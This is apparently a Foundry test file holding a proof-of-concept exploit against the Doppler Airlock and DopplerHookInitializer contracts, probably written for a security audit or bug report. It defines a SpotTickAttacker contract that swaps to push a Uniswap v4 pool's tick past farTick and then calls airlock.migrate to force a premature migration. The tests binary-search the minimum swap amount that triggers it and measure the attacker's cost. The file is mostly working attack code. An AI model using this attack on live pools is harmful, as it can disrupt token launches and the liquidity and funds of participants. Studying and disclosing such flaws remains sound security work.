// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.24;

import { Deployers } from "@uniswap/v4-core/test/utils/Deployers.sol";
import { IPoolManager } from "@v4-core/interfaces/IPoolManager.sol";
import { Hooks } from "@v4-core/libraries/Hooks.sol";
import { StateLibrary } from "@v4-core/libraries/StateLibrary.sol";
import { TickMath } from "@v4-core/libraries/TickMath.sol";
import { PoolSwapTest } from "@v4-core/test/PoolSwapTest.sol";
import { TestERC20 } from "@v4-core/test/TestERC20.sol";
import { Currency, greaterThan } from "@v4-core/types/Currency.sol";
import { PoolId } from "@v4-core/types/PoolId.sol";
import { PoolKey } from "@v4-core/types/PoolKey.sol";

import { Airlock, CreateParams, ModuleState } from "src/Airlock.sol";
import { GovernanceFactory } from "src/governance/GovernanceFactory.sol";
import { DopplerHookInitializer, InitData, PoolStatus } from "src/initializers/DopplerHookInitializer.sol";
import { IGovernanceFactory } from "src/interfaces/IGovernanceFactory.sol";
import { ILiquidityMigrator } from "src/interfaces/ILiquidityMigrator.sol";
import { IPoolInitializer } from "src/interfaces/IPoolInitializer.sol";
import { ITokenFactory } from "src/interfaces/ITokenFactory.sol";
import { Curve } from "src/libraries/Multicurve.sol";
import { DopplerERC20V1Factory } from "src/tokens/DopplerERC20V1Factory.sol";
import { BeneficiaryData } from "src/types/BeneficiaryData.sol";
import { WAD } from "src/types/Wad.sol";
import { dopplerERC20V1FactoryData, predictDopplerERC20V1Address } from "test/shared/DopplerERC20V1FactoryHelper.sol";

contract LiquidityMigratorSink is ILiquidityMigrator {
    receive() external payable { }

    function initialize(address, address, bytes memory) external pure override returns (address) {
        return address(0xdeadbeef);
    }

    function migrate(uint160, address, address, address) external payable override returns (uint256) {
        return 0;
    }
}

contract SpotTickAttacker {
    Airlock public immutable airlock;
    PoolSwapTest public immutable swapRouter;
    TestERC20 public immutable numeraire;

    constructor(Airlock _airlock, PoolSwapTest _swapRouter, TestERC20 _numeraire) {
        airlock = _airlock;
        swapRouter = _swapRouter;
        numeraire = _numeraire;
    }

    function moveTickOnly(PoolKey memory poolKey, bool isToken0, uint256 amountIn) external {
        numeraire.approve(address(swapRouter), type(uint256).max);

        IPoolManager.SwapParams memory swapParams = IPoolManager.SwapParams({
            zeroForOne: !isToken0,
            amountSpecified: -int256(amountIn),
            sqrtPriceLimitX96: !isToken0 ? TickMath.MIN_SQRT_PRICE + 1 : TickMath.MAX_SQRT_PRICE - 1
        });

        swapRouter.swap(poolKey, swapParams, PoolSwapTest.TestSettings(false, false), new bytes(0));
    }

    function attack(address asset, PoolKey memory poolKey, bool isToken0, uint256 amountIn) external {
        this.moveTickOnly(poolKey, isToken0, amountIn);
        airlock.migrate(asset);
    }
}

contract SpotTickPrematureMigrationPoC is Deployers {
    using StateLibrary for IPoolManager;

    address internal airlockOwner = makeAddr("AirlockOwner");

    Airlock internal airlock;
    DopplerHookInitializer internal initializer;
    DopplerERC20V1Factory internal tokenFactory;
    GovernanceFactory internal governanceFactory;
    LiquidityMigratorSink internal liquidityMigrator;
    TestERC20 internal numeraire;

    struct TestSetup {
        address asset;
        PoolKey poolKey;
        PoolId poolId;
        int24 tickBefore;
        int24 farTick;
        bool isToken0;
    }

    function setUp() public {
        deployFreshManagerAndRouters();

        numeraire = new TestERC20(1e48);

        airlock = new Airlock(airlockOwner);
        tokenFactory = new DopplerERC20V1Factory(address(airlock));
        governanceFactory = new GovernanceFactory(address(airlock));

        initializer = DopplerHookInitializer(
            payable(address(
                    uint160(
                        Hooks.BEFORE_INITIALIZE_FLAG | Hooks.AFTER_ADD_LIQUIDITY_FLAG
                            | Hooks.AFTER_REMOVE_LIQUIDITY_FLAG | Hooks.AFTER_SWAP_FLAG
                            | Hooks.AFTER_SWAP_RETURNS_DELTA_FLAG
                    ) ^ (0x4444 << 144)
                ))
        );

        deployCodeTo("DopplerHookInitializer", abi.encode(address(airlock), address(manager)), address(initializer));

        liquidityMigrator = new LiquidityMigratorSink();

        address[] memory modules = new address[](4);
        modules[0] = address(tokenFactory);
        modules[1] = address(governanceFactory);
        modules[2] = address(initializer);
        modules[3] = address(liquidityMigrator);

        ModuleState[] memory states = new ModuleState[](4);
        states[0] = ModuleState.TokenFactory;
        states[1] = ModuleState.GovernanceFactory;
        states[2] = ModuleState.PoolInitializer;
        states[3] = ModuleState.LiquidityMigrator;

        vm.prank(airlockOwner);
        airlock.setModuleState(modules, states);
    }

    function test_01_findMinimumAmountToCrossFarTick() public {
        TestSetup memory s = _createPool(bytes32(uint256(111)));

        SpotTickAttacker attacker = new SpotTickAttacker(airlock, swapRouter, numeraire);

        uint256 highBound = 1e40;
        numeraire.transfer(address(attacker), highBound * 2);

        assertTrue(
            _movesPastFarTick(attacker, s.poolKey, s.poolId, s.isToken0, s.farTick, highBound),
            "highBound does not cross farTick"
        );

        uint256 low = 1;
        uint256 high = highBound;

        for (uint256 i; i < 160; ++i) {
            uint256 mid = (low + high) / 2;

            if (_movesPastFarTick(attacker, s.poolKey, s.poolId, s.isToken0, s.farTick, mid)) {
                high = mid;
            } else {
                low = mid + 1;
            }
        }

        emit log_named_uint("MINIMUM_AMOUNT_IN_TO_TRIGGER_MIGRATION", high);
        emit log_named_int("tickBefore", s.tickBefore);
        emit log_named_int("farTick", s.farTick);

        attacker.moveTickOnly(s.poolKey, s.isToken0, high);

        (, int24 tickAtMinimum,,) = manager.getSlot0(s.poolId);
        emit log_named_int("tickAtMinimum", tickAtMinimum);

        if (s.isToken0) {
            assertGe(tickAtMinimum, s.farTick, "minimum amount did not cross farTick");
        } else {
            assertLe(tickAtMinimum, s.farTick, "minimum amount did not cross farTick");
        }
    }

    function test_02_minimumAmountCanTriggerMigration() public {
        TestSetup memory s = _createPool(bytes32(uint256(222)));

        SpotTickAttacker attacker = new SpotTickAttacker(airlock, swapRouter, numeraire);

        uint256 highBound = 1e40;
        numeraire.transfer(address(attacker), highBound * 2);

        uint256 minimumAmount = _findMinimumAmount(attacker, s.poolKey, s.poolId, s.isToken0, s.farTick, highBound);

        emit log_named_uint("minimumAmount", minimumAmount);

        vm.expectRevert();
        airlock.migrate(s.asset);

        attacker.moveTickOnly(s.poolKey, s.isToken0, minimumAmount);

        (, int24 tickAfterMove,,) = manager.getSlot0(s.poolId);
        emit log_named_int("tickAfterMove", tickAfterMove);

        if (s.isToken0) {
            assertGe(tickAfterMove, s.farTick);
        } else {
            assertLe(tickAfterMove, s.farTick);
        }

        airlock.migrate(s.asset);

        (,,,, PoolStatus statusAfter,,) = initializer.getState(s.asset);
        assertEq(uint8(statusAfter), uint8(PoolStatus.Exited), "migration did not happen");
    }

    function test_03_attackerCanSwapAndMigrateInOneExternalCall() public {
        TestSetup memory s = _createPool(bytes32(uint256(333)));

        SpotTickAttacker attacker = new SpotTickAttacker(airlock, swapRouter, numeraire);

        uint256 highBound = 1e40;
        numeraire.transfer(address(attacker), highBound * 2);

        uint256 minimumAmount = _findMinimumAmount(attacker, s.poolKey, s.poolId, s.isToken0, s.farTick, highBound);

        emit log_named_uint("oneTx_minimumAmount", minimumAmount);
        emit log_named_int("oneTx_tickBefore", s.tickBefore);
        emit log_named_int("oneTx_farTick", s.farTick);

        vm.expectRevert();
        airlock.migrate(s.asset);

        attacker.attack(s.asset, s.poolKey, s.isToken0, minimumAmount);

        (,,,, PoolStatus statusAfter,,) = initializer.getState(s.asset);
        assertEq(uint8(statusAfter), uint8(PoolStatus.Exited), "one tx migration failed");
    }

    function test_04_currentMockCannotProveProfitOnlyCost() public {
        TestSetup memory s = _createPool(bytes32(uint256(444)));

        SpotTickAttacker attacker = new SpotTickAttacker(airlock, swapRouter, numeraire);

        uint256 highBound = 1e40;
        numeraire.transfer(address(attacker), highBound * 2);

        uint256 minimumAmount = _findMinimumAmount(attacker, s.poolKey, s.poolId, s.isToken0, s.farTick, highBound);

        uint256 attackerNumeraireBefore = numeraire.balanceOf(address(attacker));

        attacker.attack(s.asset, s.poolKey, s.isToken0, minimumAmount);

        uint256 attackerNumeraireAfter = numeraire.balanceOf(address(attacker));

        emit log_named_uint("minimumTriggerCost", minimumAmount);
        emit log_named_uint("attackerNumeraireBefore", attackerNumeraireBefore);
        emit log_named_uint("attackerNumeraireAfter", attackerNumeraireAfter);
        emit log_named_int(
            "attackerNumerairePnL_without_real_migrator",
            int256(attackerNumeraireAfter) - int256(attackerNumeraireBefore)
        );

        // With LiquidityMigratorSink, there is no post-migration market.
        // So this test intentionally proves cost/reachability, not profit.
        assertLt(attackerNumeraireAfter, attackerNumeraireBefore);
    }

    function _findMinimumAmount(
        SpotTickAttacker attacker,
        PoolKey memory poolKey,
        PoolId poolId,
        bool isToken0,
        int24 farTick,
        uint256 highBound
    ) internal returns (uint256 minimumAmount) {
        assertTrue(
            _movesPastFarTick(attacker, poolKey, poolId, isToken0, farTick, highBound),
            "highBound does not cross farTick"
        );

        uint256 low = 1;
        uint256 high = highBound;

        for (uint256 i; i < 160; ++i) {
            uint256 mid = (low + high) / 2;

            if (_movesPastFarTick(attacker, poolKey, poolId, isToken0, farTick, mid)) {
                high = mid;
            } else {
                low = mid + 1;
            }
        }

        return high;
    }

    function _movesPastFarTick(
        SpotTickAttacker attacker,
        PoolKey memory poolKey,
        PoolId poolId,
        bool isToken0,
        int24 farTick,
        uint256 amountIn
    ) internal returns (bool) {
        uint256 snap = vm.snapshotState();

        try attacker.moveTickOnly(poolKey, isToken0, amountIn) {
            (, int24 tickAfter,,) = manager.getSlot0(poolId);

            vm.revertToState(snap);

            if (isToken0) {
                return tickAfter >= farTick;
            } else {
                return tickAfter <= farTick;
            }
        } catch {
            vm.revertToState(snap);
            return false;
        }
    }

    function _createPool(bytes32 salt) internal returns (TestSetup memory s) {
        uint256 initialSupply = 1e27;

        address predictedAsset = predictDopplerERC20V1Address(tokenFactory, salt);

        InitData memory initData = _prepareInitData(predictedAsset);

        CreateParams memory params = CreateParams({
            initialSupply: initialSupply,
            numTokensToSell: initialSupply,
            numeraire: address(numeraire),
            tokenFactory: ITokenFactory(tokenFactory),
            tokenFactoryData: dopplerERC20V1FactoryData(
                "Spot Tick Attack Token", "SPOT", "TOKEN_URI", 0, 0, address(0), new address[](0)
            ),
            governanceFactory: IGovernanceFactory(governanceFactory),
            governanceFactoryData: abi.encode("Spot Tick Attack Token", 7200, 50_400, 0),
            poolInitializer: IPoolInitializer(initializer),
            poolInitializerData: abi.encode(initData),
            liquidityMigrator: ILiquidityMigrator(liquidityMigrator),
            liquidityMigratorData: new bytes(0),
            integrator: address(0),
            salt: salt
        });

        (address asset,,,,) = airlock.create(params);
        require(asset == predictedAsset, "asset mismatch");

        (,,,, PoolStatus statusBefore, PoolKey memory poolKey, int24 farTick) = initializer.getState(asset);

        assertEq(uint8(statusBefore), uint8(PoolStatus.Initialized), "wrong initial status");

        PoolId poolId = poolKey.toId();
        (, int24 tickBefore,,) = manager.getSlot0(poolId);

        bool isToken0 = asset == Currency.unwrap(poolKey.currency0);

        emit log_named_int("tickBefore", tickBefore);
        emit log_named_int("farTick", farTick);
        emit log_named_string("assetIsToken0", isToken0 ? "true" : "false");

        s = TestSetup({
            asset: asset, poolKey: poolKey, poolId: poolId, tickBefore: tickBefore, farTick: farTick, isToken0: isToken0
        });
    }

    function _prepareInitData(address token) internal view returns (InitData memory) {
        Curve[] memory curves = new Curve[](10);
        int24 tickSpacing = 8;

        for (uint256 i; i < 10; ++i) {
            curves[i] =
                Curve({ tickLower: int24(uint24(i * 16_000)), tickUpper: 240_000, numPositions: 10, shares: WAD / 10 });
        }

        Currency currency0 = Currency.wrap(address(numeraire));
        Currency currency1 = Currency.wrap(address(token));

        (currency0, currency1) = greaterThan(currency0, currency1) ? (currency1, currency0) : (currency0, currency1);

        return InitData({
            fee: 0,
            tickSpacing: tickSpacing,
            farTick: 200_000,
            curves: curves,
            beneficiaries: new BeneficiaryData[](0),
            dopplerHook: address(0),
            onInitializationDopplerHookCalldata: new bytes(0),
            graduationDopplerHookCalldata: new bytes(0)
        });
    }

    function test_05_minimumCostAndMoneyValue() public {
        TestSetup memory s = _createPool(bytes32(uint256(555)));

        SpotTickAttacker attacker = new SpotTickAttacker(airlock, swapRouter, numeraire);

        uint256 highBound = 1e40;
        numeraire.transfer(address(attacker), highBound * 2);

        uint256 minimumAmount = _findMinimumAmount(attacker, s.poolKey, s.poolId, s.isToken0, s.farTick, highBound);

        emit log_named_uint("minimumCost_raw", minimumAmount);

        // Assumes numeraire has 18 decimals.
        emit log_named_decimal_uint("minimumCost_numeraire_18_decimals", minimumAmount, 18);

        // If numeraire is $1 stablecoin, this equals USD value.
        emit log_named_decimal_uint("minimumCost_USD_if_numeraire_is_1_USD", minimumAmount, 18);

        uint256 attackerNumeraireBefore = numeraire.balanceOf(address(attacker));

        attacker.attack(s.asset, s.poolKey, s.isToken0, minimumAmount);

        uint256 attackerNumeraireAfter = numeraire.balanceOf(address(attacker));

        emit log_named_uint("attackerNumeraireBefore_raw", attackerNumeraireBefore);
        emit log_named_uint("attackerNumeraireAfter_raw", attackerNumeraireAfter);

        int256 pnlRaw = int256(attackerNumeraireAfter) - int256(attackerNumeraireBefore);

        emit log_named_int("attackerPnL_raw", pnlRaw);

        // With LiquidityMigratorSink, there is no post-migration sell market.
        // So current PoC proves the attack is costly, not profitable.
        assertLt(attackerNumeraireAfter, attackerNumeraireBefore, "unexpected profit with sink migrator");

        uint256 actualLoss = attackerNumeraireBefore - attackerNumeraireAfter;

        emit log_named_uint("actualLoss_raw", actualLoss);
        emit log_named_decimal_uint("actualLoss_numeraire_18_decimals", actualLoss, 18);

        assertEq(actualLoss, minimumAmount, "loss should equal minimum trigger amount");
    }
}

